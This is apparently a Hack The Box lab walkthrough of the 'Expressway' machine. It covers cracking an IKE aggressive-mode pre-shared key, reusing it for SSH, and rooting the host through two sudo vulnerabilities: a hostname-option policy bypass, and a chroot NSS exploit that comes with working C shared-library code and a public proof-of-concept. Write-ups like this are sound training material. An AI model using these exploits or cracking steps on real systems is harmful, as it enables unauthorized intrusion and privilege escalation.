
# Hack The Box — Expressway
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** Expressway  
**Operating System:** Debian Linux  
**Difficulty:** Easy  
**Initial Access:** IKE Aggressive Mode PSK Cracking  
**Privilege Escalation:** CVE-2025-32462 / CVE-2025-32463

---

## 1. Reconnaissance

### 1.1 TCP Port Scanning

I started by scanning the target with RustScan to quickly identify exposed TCP services.

```bash
iamwhoiam@stp369:~/HTB/Expressway$ rustscan -a <TARGET_IP>
```

**Results:**

```text
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 10.0p2 Debian 8 (protocol 2.0)
```

Only SSH was accessible over TCP. There were no HTTP, FTP, or SMB services to investigate.

Since the TCP scan revealed very little, I moved on to UDP enumeration. This is particularly important when investigating systems that may expose VPN-related services.

### 1.2 UDP Port Scanning

I used Nmap to scan for UDP services:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ sudo nmap -sU --min-rate 10000 <TARGET_IP>
```

**Results:**

```text
PORT      STATE         SERVICE
68/udp    open|filtered dhcpc
69/udp    open|filtered tftp
500/udp   open          isakmp
4500/udp  open|filtered nat-t-ike
```

The most interesting discovery was UDP port 500, which is used by ISAKMP/IKE for IPsec VPN negotiation.

Port 4500 also appeared, indicating possible IPsec NAT Traversal support. Together, these results suggested that an IPsec VPN service was running on the target.

UDP port 69 was also detected, indicating TFTP. Since TFTP does not normally provide directory listings or service banners, I kept it in mind for later enumeration.

### 1.3 Identifying the IKE Configuration

To obtain additional information about the VPN service, I ran a more targeted scan:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ sudo nmap -sU -p 500 -sCV <TARGET_IP>
```

**Results:**

```text
500/udp open  isakmp?
| ike-version:
|   attributes:
|     XAUTH
|_    Dead Peer Detection v1.0
```

The scan identified two useful attributes:

- **XAUTH:** Extended authentication used by some IPsec VPN configurations.
- **Dead Peer Detection:** A mechanism used to check whether the remote VPN peer is still reachable.

These findings made IKE enumeration the next logical step.

---

## 2. IKE Enumeration

### 2.1 Understanding Main Mode and Aggressive Mode

Before attempting to extract VPN authentication material, it is useful to understand the two IKE Phase 1 negotiation modes.

**Main Mode**

Main Mode uses a six-message exchange. The communicating parties establish security parameters and exchange information before the identity is protected. An observer generally cannot read the identity from the exchange.

**Aggressive Mode**

Aggressive Mode completes the initial negotiation in three messages. The initiator's identity is transmitted in the first exchange, before the session keys have been established.

When Aggressive Mode uses pre-shared-key authentication, the exchange can expose material that allows an attacker to capture the PSK authentication hash and attempt an offline password attack.

This is especially relevant in VPN deployments that use shared secrets for multiple users or groups.

### 2.2 Checking the Main Mode Response

I first used `ike-scan` to inspect the target's IKE response:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ ike-scan <TARGET_IP>
```

**Output:**

```text
<TARGET_IP> Main Mode Handshake returned
HDR=(CKY-R=e87be20a68db8232)
SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK
LifeType=Seconds LifeDuration=28800)
VID=09002689dfd6b712 (XAUTH)
VID=afcad71368a1f1c96b8696fc77570100 (Dead Peer Detection v1.0)
```

The response revealed the following configuration:

| Attribute | Value |
|---|---|
| Encryption | 3DES |
| Hash | SHA1 |
| Diffie-Hellman Group | 2 (modp1024) |
| Authentication | PSK |
| Session Lifetime | 28800 seconds |
| Additional Authentication | XAUTH |

The service responded to Main Mode. I then tested whether Aggressive Mode was also supported.

### 2.3 Extracting the VPN Identity

The following command requests an Aggressive Mode exchange:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ ike-scan -A <TARGET_IP>
```

**Output:**

```text
<TARGET_IP> Aggressive Mode Handshake returned
HDR=(CKY-R=47b7c6c3686400a8)
SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK
LifeType=Seconds LifeDuration=28800)
KeyExchange(128 bytes)
Nonce(32 bytes)
ID(Type=ID_USER_FQDN, Value=ike@expressway.htb)
VID=09002689dfd6b712 (XAUTH)
VID=afcad71368a1f1c96b8696fc77570100 (Dead Peer Detection v1.0)
Hash(20 bytes)
```

The exchange disclosed the VPN identity:

```text
ike@expressway.htb
```

It also returned the authentication hash required for an offline PSK attack.

---

## 3. Capturing and Cracking the VPN PSK

### 3.1 Saving the IKE Authentication Data

I used the `--pskcrack` option to save the Aggressive Mode exchange into a file:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ ike-scan -A <TARGET_IP> --pskcrack=out.txt
```

The command returned an Aggressive Mode handshake and saved the captured data.

I checked the resulting file:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ cat out.txt
```

The output contained a colon-separated IKE PSK record, including the cookies, Diffie-Hellman values, and authentication data.

### 3.2 Cracking with Hashcat

The captured record corresponds to Hashcat mode `5400`, which is used for IKE-PSK SHA1.

I supplied the RockYou wordlist:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ hashcat -m 5400 out.txt /usr/share/wordlists/rockyou.txt
```

**Cracking result:**

```text
Hash-mode was not specified with -m. Attempting to auto-detect hash mode.

5400 | IKE-PSK SHA1 | Network Protocol

[...snip...]

Status...........: Cracked
Hash.Mode........: 5400 (IKE-PSK SHA1)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)

freakingrockstarontheroad
```

The recovered pre-shared key was:

```text
freakingrockstarontheroad
```

### 3.3 Alternative: Using psk-crack

The same captured PSK data can also be tested with `psk-crack`:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ psk-crack -d /usr/share/wordlists/rockyou.txt out.txt
```

The password was successfully recovered using the supplied wordlist.

---

## 4. Initial Access — SSH as ike

The recovered VPN PSK was also accepted as the SSH password for the `ike` account.

I attempted an SSH connection:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ ssh ike@<TARGET_IP>
```

**Password:**

```text
freakingrockstarontheroad
```

The login was successful.

```text
Linux expressway.htb 6.16.7+deb14-amd64 #1 SMP PREEMPT_DYNAMIC
Debian 6.16.7-1 (2025-09-11) x86_64

ike@expressway:~$
```

I now had an interactive shell as the user `ike`.

---

## 5. Post-Exploitation Enumeration

### 5.1 Checking the User Environment

The home directory contained very little useful information. The `.bash_history` file was linked to `/dev/null`, preventing normal shell history from being retained.

I also checked the available user accounts and did not find other ordinary interactive users that immediately suggested another path.

### 5.2 Checking Sudo Permissions

The first privilege-escalation check was the user's sudo configuration:

```bash
ike@expressway:~$ sudo -l
```

**Output:**

```text
[sudo] password for ike:
Sorry, user ike may not run sudo on expressway.
```

The user did not have permission to execute sudo commands on the current hostname.

However, the hostname mentioned in the error message became interesting later when I discovered a second hostname in the system logs.

### 5.3 Enumerating SUID Executables

I searched the filesystem for SUID-enabled executables:

```bash
ike@expressway:~$ find / -perm -4000 -type f 2>/dev/null
```

Among the results, two sudo binaries stood out:

```text
/usr/bin/sudo
/usr/local/bin/sudo
```

Having two separate sudo installations is unusual, so I checked their versions.

```bash
ike@expressway:~$ /usr/bin/sudo --version
```

```text
Sudo version 1.9.13p3
```

I then checked the second binary:

```bash
ike@expressway:~$ /usr/local/bin/sudo --version
```

```text
Sudo version 1.9.17
```

The machine contained two different sudo versions:

| Binary | Version |
|---|---|
| `/usr/bin/sudo` | 1.9.13p3 |
| `/usr/local/bin/sudo` | 1.9.17 |

This was an important discovery because both versions fall within the affected range of certain sudo vulnerabilities.

Two relevant vulnerabilities to investigate were:

- **CVE-2025-32462:** Sudo host-option policy bypass.
- **CVE-2025-32463:** Sudo chroot-related NSS library loading vulnerability.

---

## 6. TFTP Enumeration

During the earlier UDP scan, port 69 was identified as TFTP.

TFTP does not provide a directory listing, but after gaining SSH access I checked the server's local TFTP directory.

```bash
ike@expressway:~$ cat /srv/tftp/ciscortr.cfg
```

The file contained a Cisco router configuration.

A simplified portion of the configuration looked like this:

```text
version 12.3

hostname expressway

crypto isakmp client configuration group rtr-remote
        key secret-password
        dns 208.67.222.222
        domain expressway.htb
        pool dynpool
```

The configuration showed that the target was associated with a VPN/router environment.

Other information in the configuration included:

- Three VLAN networks: `10.0.1.0/24`, `10.0.2.0/24`, and `10.0.3.0/24`.
- A VPN peer at `192.168.100.1`.
- Wireless network names including `cisco`, `ciscowep`, and `ciscowpa`.

Although the displayed configuration had masked credential values, the file itself was accessible through the externally exposed TFTP service.

I verified this from my attacker machine:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ curl -s tftp://<TARGET_IP>/ciscortr.cfg | head
```

---

## 7. Discovering an Additional Hostname Through Squid Logs

While examining the system, I noticed that Squid was installed. The proxy service was not currently running, but old log files were still available.

I searched the logs for references to the machine hostname:

```bash
ike@expressway:~$ grep -r "expressway" /var/log/ 2>/dev/null
```

One useful entry appeared:

```text
squid/access.log.1:
1753229688.902 0 192.168.68.50 TCP_DENIED/403 3807
GET http://offramp.expressway.htb - HIER_NONE/- text/html
```

This revealed another hostname:

```text
offramp.expressway.htb
```

This discovery became important because sudo can use host-specific rules in its configuration.

The difference between `expressway.htb` and `offramp.expressway.htb` suggested that the sudo policy might grant different permissions depending on the hostname being evaluated.

---

## 8. Privilege Escalation

### 8.1 CVE-2025-32462 — Sudo Hostname Policy Bypass

CVE-2025-32462 affects sudo versions before 1.9.17p1 when host-specific rules are configured in sudoers.

The vulnerability can allow a user to supply a different hostname using sudo's `-h` option and have the policy evaluated against that supplied hostname instead of the actual local hostname.

This can become dangerous when the sudoers configuration grants permissions on one host but explicitly restricts them on another.

In this machine, the relevant sudoers configuration was:

```text
Host_Alias     SERVERS        = expressway.htb, offramp.expressway.htb
Host_Alias     PROD           = expressway.htb

ike            SERVERS, !PROD = NOPASSWD:ALL
ike            offramp.expressway.htb = NOPASSWD:ALL
```

The policy distinguishes between the two hostnames:

- `expressway.htb` is treated as the production host.
- `offramp.expressway.htb` is included in the permitted host configuration.
- The `ike` account is intended to receive passwordless sudo access on the permitted host, but not on the production host.

Because the vulnerable sudo version allows the hostname supplied through `-h` to influence policy evaluation, I tested the alternate hostname.

### 8.2 Exploiting the Hostname Check

I ran:

```bash
ike@expressway:~$ sudo -h offramp.expressway.htb id
```

**Output:**

```text
uid=0(root) gid=0(root) groups=0(root)
```

The command executed with root privileges.

I then requested a root login shell:

```bash
ike@expressway:~$ sudo -h offramp.expressway.htb -i
```

**Result:**

```text
root@expressway:~#
```

Privilege escalation was successful.

The same vulnerable behavior was observed with both sudo installations. The system-installed binary may perform an additional hostname-resolution step, so its response can be delayed.

---

## 9. Alternative Privilege Escalation — CVE-2025-32463

Another possible route on this machine is CVE-2025-32463, which affects sudo versions from 1.9.14 up to versions before 1.9.17p1.

This vulnerability is related to sudo's `--chroot` option and the way it handles Name Service Switch (NSS) configuration files.

### 9.1 Understanding the Vulnerability

The Name Service Switch uses `/etc/nsswitch.conf` to determine how system information is retrieved.

For example:

```text
passwd: files
group: files
```

The `files` source uses local files such as `/etc/passwd` and `/etc/group`.

In vulnerable sudo versions, the `--chroot` option can cause sudo to load an attacker-controlled NSS configuration during policy processing.

If an attacker can provide a crafted `nsswitch.conf` and a corresponding shared library, loading that library can execute code with elevated privileges.

This issue applies to the newer `/usr/local/bin/sudo` installation on this machine.

### 9.2 Preparing the Working Directory

I created a temporary directory and moved into it:

```bash
ike@expressway:~$ STAGE=$(mktemp -d)
ike@expressway:~$ cd "$STAGE"
```

Next, I created the directory structure required for the fake root filesystem and NSS library:

```bash
ike@expressway:/tmp/tmp.AEMIRU8Jqx$ mkdir -p newroot/etc libnss_
```

### 9.3 Creating a Malicious NSS Configuration

I created an alternative `nsswitch.conf` file:

```bash
ike@expressway:/tmp/tmp.AEMIRU8Jqx$ echo "passwd: /GOKU" > newroot/etc/nsswitch.conf
```

The unusual NSS entry causes the loader to look for a library named:

```text
libnss_/GOKU.so.2
```

### 9.4 Writing the Shared Library

The following C program defines a constructor function. A constructor runs automatically when the shared library is loaded.

```c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) void pwn(void) {
    setreuid(0, 0);
    setregid(0, 0);
    chdir("/");
    execl("/bin/bash", "/bin/bash", NULL);
}
```

I saved the code as `pwn.c`.

### 9.5 Compiling the Library

I compiled the shared object at the expected location:

```bash
ike@expressway:/tmp/tmp.AEMIRU8Jqx$ gcc -shared -fPIC -o libnss_/GOKU.so.2 pwn.c
```

The resulting directory structure was:

```text
/tmp/tmp.AEMIRU8Jqx/
├── newroot/
│   └── etc/
│       └── nsswitch.conf
├── libnss_/
│   └── GOKU.so.2
└── pwn.c
```

The constructor is designed to execute when the library is loaded. The relative library path is resolved from the working directory used during exploitation.

### 9.6 Triggering the Vulnerability

I invoked the vulnerable sudo binary with the crafted chroot directory:

```bash
ike@expressway:/tmp/tmp.AEMIRU8Jqx$ /usr/local/bin/sudo --chroot newroot true
```

**Result:**

```text
root@expressway:/#
```

The malicious library was loaded during sudo's processing, and its constructor launched a root shell.

The older system-installed sudo version does not support this exploitation path because it predates the introduction of the relevant `--chroot` functionality.

For comparison:

```bash
ike@expressway:/tmp/tmp.AEMIRU8Jqx$ /usr/bin/sudo --chroot newroot true
```

**Output:**

```text
[sudo] password for ike:
sudo: you are not permitted to use the -R option with true
```

---

## 10. Alternative Exploit Script for CVE-2025-32463

Instead of preparing the NSS directory structure manually, an existing proof-of-concept can automate the exploitation process.

### 10.1 Clone the Repository

From the attacker machine:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ git clone https://github.com/pr0v3rbs/CVE-2025-32463_chwoot.git
```

Move into the repository:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ cd CVE-2025-32463_chwoot
```

### 10.2 Transfer the Script to the Target

Copy the exploit script to the target:

```bash
iamwhoiam@stp369:~/HTB/Expressway$ scp sudo-chwoot.sh ike@<TARGET_IP>:/tmp/
```

### 10.3 Set Execute Permission

After connecting to the target:

```bash
ike@expressway:~$ cd /tmp
ike@expressway:/tmp$ chmod +x sudo-chwoot.sh
```

### 10.4 Execute the Exploit

The script accepts a command as an argument. For example, the following command attempts to read the root flag:

```bash
ike@expressway:/tmp$ ./sudo-chwoot.sh cat /root/root.txt
```
![](images/2.png)
### 10.5 How the Exploit Works

The proof-of-concept automates the following operations:

**1. Creating a temporary staging directory**

```bash
STAGE=$(mktemp -d /tmp/sudowoot.stage.XXXXXX)
cd "${STAGE?}" || exit 1
```

**2. Preparing malicious C code**

The exploit generates a shared library with a constructor that executes a supplied command:

```c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) void woot(void) {
    setreuid(0,0);
    setregid(0,0);
    chdir("/");
    execl("/bin/sh", "sh", "-c", "${CMD_C_ESCAPED}", NULL);
}
```

**3. Creating the fake NSS configuration**

```bash
mkdir -p woot/etc libnss_
echo "passwd: /woot1337" > woot/etc/nsswitch.conf
cp /etc/group woot/etc
```

**4. Compiling the malicious NSS library**

```bash
gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 woot1337.c
```

The generated library is then loaded through the vulnerable sudo chroot processing path. Its initialization function executes the requested command with elevated privileges.

---

## 11. Conclusion

The Expressway machine demonstrates why UDP enumeration should not be skipped during reconnaissance.

The initial TCP scan exposed only SSH, but the UDP scan revealed an IPsec VPN service. By testing IKE Aggressive Mode, I recovered the VPN identity and captured the PSK authentication material. An offline dictionary attack recovered the shared secret, which was also reused as the SSH password for the `ike` account.

For privilege escalation, two separate sudo vulnerabilities were available:

| Vulnerability | Component | Exploitation idea |
|---|---|---|
| CVE-2025-32462 | Sudo | Hostname-based sudo policy bypass |
| CVE-2025-32463 | Sudo | Chroot and NSS shared-library loading |

The first route used the hostname `offramp.expressway.htb` to bypass the intended host restriction. The second route abused the vulnerable `--chroot` processing behavior to load a malicious NSS library.

### Key Takeaways

- Always include UDP scanning when enumerating a target.
- IKE Aggressive Mode can expose information useful for offline PSK cracking.
- Reusing VPN credentials for SSH can turn a VPN weakness into direct host access.
- TFTP may expose useful configuration files even though it does not provide directory listings.
- Old application logs can reveal additional hostnames and infrastructure details.
- Multiple installed versions of the same privileged utility deserve closer inspection.
- Host-specific sudo rules must be configured and tested carefully.
- Keep sudo updated to versions containing fixes for known vulnerabilities.

**Attack Path:**

```text
UDP Enumeration
      |
      v
IKE Service on UDP 500
      |
      v
IKE Aggressive Mode
      |
      v
Extract VPN Identity and PSK Hash
      |
      v
Offline PSK Cracking
      |
      v
SSH Login as ike
      |
      v
Enumerate Sudo Versions and Hostnames
      |
      v
CVE-2025-32462 / CVE-2025-32463
      |
      v
Root Access
```

**Disclaimer:** This write-up documents testing performed in the intentionally vulnerable Hack The Box environment. Use these techniques only on systems for which you have explicit authorization.
